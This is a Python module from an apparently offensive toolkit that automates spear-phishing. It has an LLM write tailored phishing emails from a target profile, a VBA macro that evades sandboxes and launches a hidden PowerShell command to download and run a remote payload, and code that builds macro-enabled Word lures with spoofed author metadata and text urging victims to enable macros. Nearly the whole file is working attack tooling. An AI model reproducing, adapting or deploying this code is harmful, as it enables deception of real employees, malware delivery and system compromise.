"""
AI-powered spear-phishing module.

Capabilities
------------
1. **Email generation** : calls ``LLMManager`` (task_type=planning) with a
   rich target profile (job title, recent events, company context) to produce
   contextually convincing phishing emails.

2. **Weaponised Word document** : uses ``python-docx`` for document content /
   metadata, then injects a VBA macro via OPC (ZIP) manipulation — converting
   a plain ``.docx`` into a macro-enabled ``.docm``.

   The VBA payload placeholder supports ``<<<PAYLOAD_URL>>>`` substitution
   and uses standard red-team obfuscation patterns (WScript.Shell →
   PowerShell download cradle).

3. **Metadata spoofing** : author, last-modified-by, company, and revision
   number are set to match the impersonated sender.
"""

import base64
import io
import os
import re
import struct
import zipfile
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, ClassVar, Dict, List, Optional, Tuple

from docx import Document
from docx.opc.constants import RELATIONSHIP_TYPE as RT
from docx.shared import Inches, Pt, RGBColor
from loguru import logger
from pydantic import BaseModel, Field

from core.llm_router import LLMError, TaskType, llm_manager

# ═══════════════════════════════════════════════════════════════════════════════
# Data models
# ═══════════════════════════════════════════════════════════════════════════════


class TargetProfile(BaseModel):
    """Information about the phishing target used to personalise the lure."""

    full_name: str = ""
    job_title: str = ""
    department: str = ""
    company: str = ""
    recent_events: List[str] = Field(default_factory=list)
    known_interests: List[str] = Field(default_factory=list)
    manager_name: str = ""
    colleagues: List[str] = Field(default_factory=list)
    email_signature: str = ""
    additional_context: str = ""


class PhishingEmail(BaseModel):
    """Generated phishing email."""

    subject: str
    sender_display: str
    body_html: str
    body_plain: str
    reasoning: str = ""  # why the LLM chose this approach
    generated_at: datetime = Field(default_factory=lambda: datetime.now(timezone.utc))


class WeaponizedDocResult(BaseModel):
    """Result of weaponised document generation."""

    file_path: str
    file_size_bytes: int
    macro_embedded: bool
    metadata_patched: Dict[str, str]
    generated_at: datetime = Field(default_factory=lambda: datetime.now(timezone.utc))


# ═══════════════════════════════════════════════════════════════════════════════
# Prompt template
# ═══════════════════════════════════════════════════════════════════════════════

PHISHING_SYSTEM_PROMPT = """\
你是一名红队社工钓鱼专家，在合法的授权安全测试范围内工作。

## 任务
根据目标画像生成一封极具迷惑性的鱼叉式钓鱼邮件。

## 原则
- 邮件内容必须与目标的岗位、部门、近期事件高度相关。
- 使用紧迫但不夸张的语气（如"领导要求的紧急事项""季度审计截止"）。
- 自然地引导目标打开附件或点击链接。
- 模仿企业内部邮件的语气和格式。
- 如果提供了 email_signature，直接复用该签名。

## 输出格式 — 纯 JSON
{
  "subject": "邮件主题",
  "sender_display": "显示的发件人名称",
  "body_plain": "纯文本正文",
  "body_html": "<html>HTML正文（包含基本格式）</html>",
  "reasoning": "为什么选择这个钓鱼角度（一句话）"
}

只输出 JSON，不要包裹在 ``` 中。"""

# ═══════════════════════════════════════════════════════════════════════════════
# Default VBA macro template
# ═══════════════════════════════════════════════════════════════════════════════

# The payload URL placeholder is replaced at document-generation time.
DEFAULT_VBA_MACRO = r"""
Private Sub Document_Open()
    On Error Resume Next
    Dim objShell As Object
    Dim objHTTP As Object
    Dim strCmd As String
    Dim strPayload As String

    ' ---- anti-sandbox delay ----
    Dim startTime As Date
    startTime = Now()
    Do While DateDiff("s", startTime, Now()) < 3
        DoEvents
    Loop

    ' ---- download cradle ----
    strPayload = "<<<PAYLOAD_URL>>>"
    Set objShell = CreateObject("WScript.Shell")

    ' PowerShell one-liner: download + execute in memory
    Dim dq: dq = Chr(34)  ' double-quote character
    strCmd = "powershell -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -Command " & dq & _
             "$p='" & strPayload & "';" & _
             "$c=(New-Object Net.WebClient).DownloadString($p);" & _
             "Invoke-Expression $c;" & dq

    objShell.Run strCmd, 0, False
    Set objShell = Nothing
End Sub

Private Sub Document_Close()
    On Error Resume Next
    ' Cleanup — remove document recovery prompts
    ActiveDocument.Saved = True
End Sub
""".strip()

# ═══════════════════════════════════════════════════════════════════════════════
# Minimal OLE2 compound-file builder (vbaProject.bin)
# ═══════════════════════════════════════════════════════════════════════════════

# Sector size for OLE2 v2 files
_SECTOR_SIZE = 512
_DIR_ENTRY_SIZE = 128

# Magic bytes for OLE2 compound files
_OLE_MAGIC = bytes.fromhex("D0CF11E0A1B11AE1")


def _build_vba_project_bin(vba_code: str) -> bytes:
    """
    Build a minimal but valid ``vbaProject.bin`` OLE2 compound file.

    The OLE2 structure contains five directory entries (Root, VBA,
    _VBA_PROJECT, PROJECT, PROJECTwm) and two data streams (VBA +
    _VBA_PROJECT).  The VBA source code is stored **uncompressed**
    in UTF-16LE so that the payload placeholder can be replaced with
    a simple byte-level substitution.
    """

    # ── Encode VBA as UTF-16LE (required by VBA runtime) ──────────────
    vba_raw = vba_code.encode("utf-16-le")

    # VBA stream content: compression byte (0x01 = uncompressed) + data
    vba_stream_data = b"\x01" + vba_raw

    # _VBA_PROJECT stream — minimal required metadata
    vba_project_data = _build_vba_project_stream()

    # PROJECT stream — project properties (empty / minimal)
    project_data = b""
    projectwm_data = b""

    streams: Dict[str, bytes] = {
        "VBA": vba_stream_data,
        "_VBA_PROJECT": vba_project_data,
        "PROJECT": project_data,
        "PROJECTwm": projectwm_data,
    }

    return _build_ole2(streams)


def _build_vba_project_stream() -> bytes:
    """Minimal _VBA_PROJECT stream required for a valid vbaProject.bin."""
    # Version marker + minimal project info
    parts = [
        b"\x01\x00",            # version
        b"\x00\x00\x00\x00",    # reserved
        b"VBA\x00",             # project name
        b"\x00" * 4,            # sys kind (win32)
        b"\xFF\xFF\xFF\xFF",    # LCID (invariant)
        b"\x00\x00\x00\x00",    # LCID (invariant — second)
        b"\x00" * 16,           # reserved
    ]
    return b"".join(parts)


def _build_ole2(streams: Dict[str, bytes]) -> bytes:
    """
    Assemble a minimal OLE2 compound file from named streams.

    Layout (512-byte sectors):

    =======  =====  ============================================
    Sector   Count  Content
    =======  =====  ============================================
    0        1      Header
    1        1      FAT
    2        N      Directory entries (1 sector per 4 entries)
    2+N      M      Stream data
    =======  =====  ============================================
    """
    # ── 1. compute sizes ──────────────────────────────────────────────
    dir_entries = 1 + len(streams)  # root + one per stream
    dir_sectors = (dir_entries * _DIR_ENTRY_SIZE + _SECTOR_SIZE - 1) // _SECTOR_SIZE

    # Stream data sectors
    stream_sectors: Dict[str, Tuple[int, int]] = {}  # name → (start_sector, count)
    cursor = 2 + dir_sectors  # first data sector after header(0) + FAT(1) + dir
    for name, data in streams.items():
        n_sec = (len(data) + _SECTOR_SIZE - 1) // _SECTOR_SIZE
        stream_sectors[name] = (cursor, n_sec)
        cursor += n_sec

    total_sectors = cursor

    # ── 2. build FAT (one entry per sector, 4 bytes each) ─────────────
    fat_entries = [0xFFFFFFFD] * total_sectors  # FFFFFFFD = end-of-chain

    # FAT[0] = header sector → end of chain
    fat_entries[0] = 0xFFFFFFFD
    # FAT[1] = FAT sector → end of chain
    fat_entries[1] = 0xFFFFFFFD
    # Directory sectors → chained
    for d in range(2, 2 + dir_sectors - 1):
        fat_entries[d] = d + 1
    if dir_sectors > 1:
        fat_entries[2 + dir_sectors - 1] = 0xFFFFFFFD

    # Stream sectors → chained within each stream
    for name, (start, n_sec) in stream_sectors.items():
        for s in range(start, start + n_sec - 1):
            fat_entries[s] = s + 1
        if n_sec > 0:
            fat_entries[start + n_sec - 1] = 0xFFFFFFFD

    fat_bytes = b"".join(struct.pack("<I", e) for e in fat_entries)
    # Pad to sector boundary
    fat_bytes = fat_bytes.ljust(_SECTOR_SIZE, b"\x00")

    # ── 3. build header ───────────────────────────────────────────────
    header = bytearray(_SECTOR_SIZE)
    header[0:8] = _OLE_MAGIC
    struct.pack_into("<H", header, 0x18, 0x003E)   # minor version ‭= 62
    struct.pack_into("<H", header, 0x1A, 0x0003)    # major version = 3 (v3)
    struct.pack_into("<H", header, 0x1C, 0xFFFE)    # byte order (little-endian)
    struct.pack_into("<H", header, 0x1E, 9)          # sector size = 2^9 = 512
    struct.pack_into("<H", header, 0x20, 6)          # mini-sector size = 2^6 = 64
    struct.pack_into("<I", header, 0x2C, 0)          # reserved
    struct.pack_into("<I", header, 0x30, dir_sectors) # number of directory sectors
    struct.pack_into("<I", header, 0x34, 1)          # number of FAT sectors
    struct.pack_into("<I", header, 0x38, 2)          # first directory sector
    struct.pack_into("<I", header, 0x3C, 0)          # transaction sequence number
    struct.pack_into("<I", header, 0x40, 0x00001000) # mini-stream cutoff
    struct.pack_into("<I", header, 0x44, 0xFFFFFFFE) # first mini-FAT sector
    struct.pack_into("<I", header, 0x48, 0)          # number of mini-FAT sectors
    struct.pack_into("<I", header, 0x4C, 0xFFFFFFFE) # first DIFAT sector
    struct.pack_into("<I", header, 0x50, 0)          # number of DIFAT sectors
    # DIFAT array (109 entries starting at 0x4C): first 109 FAT sector indices
    for i in range(109):
        struct.pack_into("<I", header, 0x4C + 4 * i, 0xFFFFFFFF)

    # ── 4. build directory ────────────────────────────────────────────
    dir_bytes = bytearray(dir_sectors * _SECTOR_SIZE)

    def write_dir_entry(offset: int, name: str, obj_type: int,
                        start_sector: int, stream_size: int,
                        left_sib: int, right_sib: int, child: int) -> None:
        """Write one 128-byte directory entry."""
        entry = bytearray(_DIR_ENTRY_SIZE)
        # Name (UTF-16LE, 64 bytes max including null terminator, length prefix)
        name_utf16 = name.encode("utf-16-le")
        name_len = min(len(name_utf16) + 2, 64)  # +2 for null terminator
        struct.pack_into("<H", entry, 0x40, len(name_utf16) + 2)
        entry[0:len(name_utf16)] = name_utf16
        # Object type: 1=storage, 2=stream, 5=root
        entry[0x42] = obj_type
        # Color flag: 0=red, 1=black
        entry[0x43] = 1
        # Sibling/child IDs (4 bytes each at 0x44, 0x48, 0x4C)
        struct.pack_into("<I", entry, 0x44, left_sib)
        struct.pack_into("<I", entry, 0x48, right_sib)
        struct.pack_into("<I", entry, 0x4C, child)
        # CLSID (16 bytes at 0x50, all zeros)
        # State bits (4 bytes at 0x60)
        # Creation time (8 bytes at 0x64)
        # Modified time (8 bytes at 0x6C)
        # Start sector (4 bytes at 0x74)
        struct.pack_into("<I", entry, 0x74, start_sector)
        # Stream size (8 bytes at 0x78)
        struct.pack_into("<Q", entry, 0x78, stream_size)

        dir_bytes[offset:offset + _DIR_ENTRY_SIZE] = entry

    # Root entry (index 0, object type 5)
    write_dir_entry(0, "Root Entry", 5, 0, 0, 0xFFFFFFFF, 0xFFFFFFFF, 1)

    # Stream entries (indices 1, 2, 3, 4)
    stream_names = ["VBA", "_VBA_PROJECT", "PROJECT", "PROJECTwm"]
    for i, sname in enumerate(stream_names):
        data = streams.get(sname, b"")
        start, n_sec = stream_sectors.get(sname, (0, 0))
        write_dir_entry(
            (i + 1) * _DIR_ENTRY_SIZE,
            sname,
            2,  # object type = stream
            start,
            len(data),
            0xFFFFFFFF,  # left sibling
            0xFFFFFFFF,  # right sibling
            0xFFFFFFFF,  # child
        )

    # ── 5. assemble file ──────────────────────────────────────────────
    buf = io.BytesIO()
    buf.write(bytes(header))
    buf.write(fat_bytes)
    buf.write(bytes(dir_bytes))

    # Pad directory to sector boundary
    dir_pad = dir_sectors * _SECTOR_SIZE - len(dir_bytes)
    if dir_pad > 0:
        buf.write(b"\x00" * dir_pad)

    # Stream data — each padded to sector boundary
    for sname in stream_names:
        data = streams.get(sname, b"")
        buf.write(data)
        n_sec = (len(data) + _SECTOR_SIZE - 1) // _SECTOR_SIZE
        pad = n_sec * _SECTOR_SIZE - len(data)
        if pad > 0:
            buf.write(b"\x00" * pad)

    return buf.getvalue()


# ═══════════════════════════════════════════════════════════════════════════════
# Spear-phishing orchestrator
# ═══════════════════════════════════════════════════════════════════════════════

class SpearPhishingEngine:
    """
    Orchestrate AI-generated phishing emails and weaponised documents.

    Usage::

        engine = SpearPhishingEngine(output_dir="./lures")
        email = await engine.generate_email(profile)
        doc = await engine.generate_weaponized_docx(
            profile, payload_url="http://192.168.1.100/stage1.ps1"
        )
    """

    def __init__(self, output_dir: str = "./lures") -> None:
        self.output_dir = Path(output_dir)
        self.output_dir.mkdir(parents=True, exist_ok=True)

    # ── email generation ──────────────────────────────────────────────

    async def generate_email(self, profile: TargetProfile) -> PhishingEmail:
        """
        Generate a spear-phishing email tailored to *profile*.

        Calls the LLM (task_type=planning → DeepSeek Pro) with a rich
        system prompt that enforces red-team opsec style.
        """
        user_prompt = self._build_profile_prompt(profile)
        logger.info(f"[phishing] generating email for {profile.full_name or profile.job_title}")

        try:
            response = await llm_manager.chat(
                [
                    {"role": "system", "content": PHISHING_SYSTEM_PROMPT},
                    {"role": "user", "content": user_prompt},
                ],
                task_type=TaskType.PLANNING,
                temperature=0.8,  # creativity for convincing text
                max_tokens=2048,
            )
            result = _extract_json(response["content"])
        except (LLMError, ValueError) as exc:
            logger.error(f"[phishing] LLM / parse failed: {exc}")
            raise RuntimeError(f"Failed to generate phishing email: {exc}") from exc

        email = PhishingEmail(
            subject=result.get("subject", "(No Subject)"),
            sender_display=result.get("sender_display", profile.manager_name or "IT Support"),
            body_html=result.get("body_html", ""),
            body_plain=result.get("body_plain", ""),
            reasoning=result.get("reasoning", ""),
        )

        logger.success(f"[phishing] email generated: '{email.subject}'")
        return email

    def _build_profile_prompt(self, profile: TargetProfile) -> str:
        """Render the target profile as a structured prompt."""
        parts = [
            f"## 目标画像",
            f"- 姓名: {profile.full_name or '(未知)'}",
            f"- 职位: {profile.job_title or '(未知)'}",
            f"- 部门: {profile.department or '(未知)'}",
            f"- 公司: {profile.company or '(未知)'}",
        ]
        if profile.manager_name:
            parts.append(f"- 直属上级: {profile.manager_name}")
        if profile.colleagues:
            parts.append(f"- 同事: {', '.join(profile.colleagues)}")
        if profile.recent_events:
            parts.append(f"- 近期事件: {'; '.join(profile.recent_events)}")
        if profile.known_interests:
            parts.append(f"- 已知兴趣: {', '.join(profile.known_interests)}")
        if profile.email_signature:
            parts.append(f"- 邮件签名:\n{profile.email_signature}")
        if profile.additional_context:
            parts.append(f"- 补充信息: {profile.additional_context}")

        return "\n".join(parts)

    # ── document generation ───────────────────────────────────────────

    async def generate_weaponized_docx(
        self,
        profile: TargetProfile,
        *,
        payload_url: str = "http://192.168.1.100/stage1.ps1",
        vba_code: Optional[str] = None,
        filename: Optional[str] = None,
        doc_title: str = "",
        doc_body: str = "",
    ) -> WeaponizedDocResult:
        """
        Create a macro-enabled ``.docm`` file with convincing content,
        spoofed metadata, and an embedded VBA payload.

        Parameters
        ----------
        profile : TargetProfile
            Used to personalise the document content and metadata.
        payload_url : str
            URL that the VBA macro will download + execute.
        vba_code : str or None
            Custom VBA code; if None, the built-in template is used.
        filename : str or None
            Output filename; auto-generated if None.
        doc_title : str
            Document title shown at the top.
        doc_body : str
            Body text (\\n-separated paragraphs).
        """
        if vba_code is None:
            vba_code = DEFAULT_VBA_MACRO

        # Substitute payload URL
        vba_code = vba_code.replace("<<<PAYLOAD_URL>>>", payload_url)

        if filename is None:
            safe_name = re.sub(r"[^\w]", "_", profile.company or "document")
            filename = f"{safe_name}_Internal_Notice.docm"

        out_path = self.output_dir / filename
        logger.info(f"[phishing] generating weaponised doc: {out_path}")

        # ── 1. Build document body with python-docx ────────────────────
        doc = Document()

        # Metadata spoofing
        cp = doc.core_properties
        cp.author = profile.manager_name or profile.full_name or "Administrator"
        cp.last_modified_by = profile.manager_name or profile.full_name or "Administrator"
        cp.title = doc_title or f"Internal Memo — {profile.company or 'Confidential'}"
        cp.subject = "Internal"
        cp.category = "Business"
        cp.revision = 2
        cp.version = 1

        # Apply styles
        style = doc.styles["Normal"]
        style.font.name = "Calibri"
        style.font.size = Pt(11)

        # Title
        if doc_title:
            heading = doc.add_heading(doc_title, level=1)
            heading.alignment = 1  # center

        # Body paragraphs
        body_text = doc_body or self._default_doc_body(profile)
        for para_text in body_text.split("\n"):
            para_text = para_text.strip()
            if para_text:
                p = doc.add_paragraph(para_text)
                p.style = doc.styles["Normal"]

        # Fake "CONFIDENTIAL" watermark hint (as a footer)
        footer = doc.sections[0].footer
        if not footer.paragraphs:
            footer.add_paragraph()
        footer.paragraphs[0].text = f"CONFIDENTIAL — {profile.company or 'Internal Use Only'}"
        footer.paragraphs[0].alignment = 1

        # ── 2. Save as .docx → convert to .docm with VBA ──────────────
        docx_buf = io.BytesIO()
        doc.save(docx_buf)
        docx_buf.seek(0)

        docm_bytes = self._inject_vba_macro(docx_buf.read(), vba_code)
        out_path.write_bytes(docm_bytes)

        result = WeaponizedDocResult(
            file_path=str(out_path.resolve()),
            file_size_bytes=len(docm_bytes),
            macro_embedded=True,
            metadata_patched={
                "author": cp.author,
                "last_modified_by": cp.last_modified_by,
                "title": cp.title,
                "revision": str(cp.revision),
            },
        )

        logger.success(
            f"[phishing] weaponized doc ready: {result.file_path} "
            f"({result.file_size_bytes:,} bytes)"
        )
        return result

    @staticmethod
    def _default_doc_body(profile: TargetProfile) -> str:
        """Fallback document body when none is provided."""
        company = profile.company or "the organisation"
        return (
            f"Dear {profile.full_name or 'Colleague'},\n\n"
            f"This is an automated notification from the {profile.department or 'IT'} department.\n\n"
            f"Please review the attached internal policy update at your earliest convenience. "
            f"This document contains important changes that affect all {company} staff members.\n\n"
            f"For security reasons, macros must be enabled to verify your identity and display "
            f"the protected content.\n\n"
            f"If you have any questions, please contact {profile.manager_name or 'your manager'} directly.\n\n"
            f"Best regards,\n"
            f"{profile.manager_name or 'IT Support'}\n"
            f"{profile.department or 'Information Technology'}"
        )

    # ── VBA macro injection (OPC manipulation) ────────────────────────

    @staticmethod
    def _inject_vba_macro(docx_bytes: bytes, vba_code: str) -> bytes:
        """
        Convert a plain ``.docx`` (Office Open XML ZIP) into a ``.docm``
        with an embedded VBA project.

        Steps
        -----
        1. Unzip the .docx into memory.
        2. Add ``word/vbaProject.bin`` (OLE2 compound file).
        3. Update ``[Content_Types].xml`` to register the VBA part.
        4. Update ``word/_rels/document.xml.rels`` to reference the VBA project.
        5. Re-zip as .docm.
        """
        in_zip = zipfile.ZipFile(io.BytesIO(docx_bytes), "r")
        out_buf = io.BytesIO()
        out_zip = zipfile.ZipFile(out_buf, "w", zipfile.ZIP_DEFLATED)

        # Copy all existing entries
        for item in in_zip.infolist():
            out_zip.writestr(item, in_zip.read(item.filename))

        # ── Add word/vbaProject.bin ─────────────────────────────────
        vba_bin = _build_vba_project_bin(vba_code)
        vba_project_uri = "word/vbaProject.bin"
        out_zip.writestr(vba_project_uri, vba_bin)

        # ── Patch [Content_Types].xml ────────────────────────────────
        ct_xml = in_zip.read("[Content_Types].xml").decode("utf-8")
        vba_ct = (
            '<Override PartName="/word/vbaProject.bin" '
            'ContentType="application/vnd.ms-office.vbaProject"/>'
        )
        if "vbaProject" not in ct_xml:
            ct_xml = ct_xml.replace(
                "</Types>", f"  {vba_ct}\n</Types>"
            )
        out_zip.writestr("[Content_Types].xml", ct_xml.encode("utf-8"))

        # ── Patch word/_rels/document.xml.rels ───────────────────────
        rels_path = "word/_rels/document.xml.rels"
        rels_xml = in_zip.read(rels_path).decode("utf-8")
        vba_rel = (
            '<Relationship Id="rIdVBA" '
            'Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" '
            'Target="vbaProject.bin"/>'
        )
        if "vbaProject" not in rels_xml:
            rels_xml = rels_xml.replace(
                "</Relationships>", f"  {vba_rel}\n</Relationships>"
            )
        out_zip.writestr(rels_path, rels_xml.encode("utf-8"))

        # ── Add word/vbaData.xml (required for some Office versions) ─
        vba_data_xml = (
            '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
            '<wne:vbaSuppData xmlns:wne="http://schemas.microsoft.com/office/word/2006/wordml">\n'
            '  <wne:mcds>\n'
            '    <wne:mcd wne:macroName="Document_Open" wne:menuName="CustomMenu" '
            'wne:progID="ToolsMcro" wne:bEncrypt="00" wne:cmg="1"/>\n'
            '  </wne:mcds>\n'
            '</wne:vbaSuppData>'
        )
        out_zip.writestr("word/vbaData.xml", vba_data_xml.encode("utf-8"))

        in_zip.close()
        out_zip.close()

        logger.debug(
            f"[phishing] VBA project injected "
            f"(vbaProject.bin: {len(vba_bin):,} bytes → docm: {out_buf.tell():,} bytes)"
        )
        return out_buf.getvalue()


# ═══════════════════════════════════════════════════════════════════════════════
# JSON helpers
# ═══════════════════════════════════════════════════════════════════════════════

def _extract_json(text: str) -> Any:
    import json as _json
    text = text.strip()
    m = re.search(r"```(?:json)?\s*([\s\S]*?)```", text)
    if m:
        text = m.group(1).strip()
    try:
        return _json.loads(text)
    except _json.JSONDecodeError:
        pass
    for pat in (r"\{[\s\S]*\}", r"\[[\s\S]*\]"):
        m = re.search(pat, text)
        if m:
            try:
                return _json.loads(m.group(0))
            except _json.JSONDecodeError:
                continue
    raise ValueError(f"Could not extract JSON: {text[:500]}")
